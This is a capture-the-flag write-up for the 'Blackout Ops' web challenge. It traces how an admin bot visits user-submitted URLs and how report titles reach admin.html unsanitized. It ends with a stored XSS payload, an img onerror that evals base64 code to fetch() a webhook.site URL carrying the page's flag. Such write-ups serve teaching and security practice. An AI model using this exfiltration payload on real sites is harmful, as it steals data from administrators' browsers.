# Blackout Ops

Let's download and analyze the source code. In this Node.js app, in routes/pages.js, we see that to get the flag we need to access the /admin page, but we must be logged in and our role must be admin

![](./images/1-page-admin.png)

Inside graphql there is the register function to sign up on this website. Our role is set to 'user' and verified is false by default. We can't change our role, but we need to verify our user with the verifyAccount mutation by sending our inviteCode

![](./images/2_1-reg-func.png)\
![](./images/2_2-ver-func.png)

Let's go to the website, register and log in, always using Burp Suite as a proxy to watch the login, but we see that we aren't given the inviteCode

![](./images/3-login.png)

Once in our dashboard we can verify our account. Let's try generating a new code: this time we get it in the response, so we copy it and verify our user

![](./images/4_1-vrfy.png)\
![](./images/4_2-code.png)

Back to the source code: there is no function to change our role to admin but, in bot.js, we find the visitReport function, which goes to local port 1337, logs in as admin and then visits a page of our choice

![](./images/5-visit-func.png)

In the config/nginx.conf file we see that port 1337 is opened and requests are forwarded to port 3000, which is the port this app listens on, as we can see in app.js. So we know that the address 127.0.0.1:1337 is this very app

![](./images/10_1-conf.png)\
![](./images/10_2-app.png)

The visitReport function is called inside submitIncidentReport, which is used when a report is submitted from the dashboard. submitIncidentReport checks that evidenceUrl starts with http:// or https:// and, without any other check, saves everything in the database, then calls visitReport with our URL and the admin credentials

![](./images/6-submit-func.png)

The cookies have the httponly flag set to true, so we can't steal them with JavaScript.
Looking at the admin.html page, we see that report titles are inserted through innerHTML without sanitization, which lets us inject arbitrary HTML/JS that will be executed in the admin's browser. The flag is inside the only h4 tag, so we can grab it this way


![](./images/7_1-httponly.png)\
![](./images/7_2-html-flag.png)\
![](./images/7_3-title.png)

Let's set up a web server with webhook.site. In the form, as the title, we put `<img src=x onerror=eval(atob('BASE64'))>`, where the base64 will be `fetch('<webhook-url>/?x='+btoa(document.querySelector('h4').innerText))`. This way the img tag will look for an image that doesn't exist and, when it fails, will make a fetch to our server passing it the flag in base64. In the evidenceUrl field we enter 127.0.0.1:1337, which, as we saw, is the same website. With GraphQL there can be problems with some characters, such as ", which is why I encoded everything in base64

![](./images/8_1-web-server.png)\
![](./images/8_2-form.png)

We submit the form and in webhook we see the request arrive with the flag in base64; we decode it to see it in cleartext

![](./images/9_1-req-web.png)\
![](./images/9_2-flag.png)
